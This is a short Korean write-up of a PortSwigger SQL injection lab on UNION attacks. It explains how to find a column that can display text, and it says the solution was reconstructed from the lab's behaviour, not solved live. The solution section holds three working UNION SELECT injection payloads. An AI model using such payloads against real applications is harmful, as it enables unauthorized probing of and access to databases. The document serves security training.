# UNION 공격: 텍스트 컬럼 찾기

- 원문: [Lab](https://portswigger.net/web-security/sql-injection/union-attacks/lab-find-column-containing-text)
- 주제: SQL injection · 난이도: 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수는 인스턴스마다 다를 수 있으니 직접 확인하며 값을 맞추세요.

## 목표

주어진 랜덤 문자열을 출력할 수 있는, 문자열 타입 컬럼을 찾는다.

## 풀이

컬럼 수(3개)를 맞춘 뒤, 문자열을 한 자리씩 옮겨 가며 어느 칸에서 에러 없이 표시되는지 본다.

```
' UNION SELECT 'abc',NULL,NULL--
' UNION SELECT NULL,'abc',NULL--
' UNION SELECT NULL,NULL,'abc'--
```

랩이 지정한 문자열(예: `'xYz123'`)을 넣어 그 값이 응답에 보이는 칸이 정답.

## 포인트

- 숫자 전용 컬럼에 문자열을 넣으면 타입 에러가 난다. 그 반응으로 컬럼 타입을 구분한다.
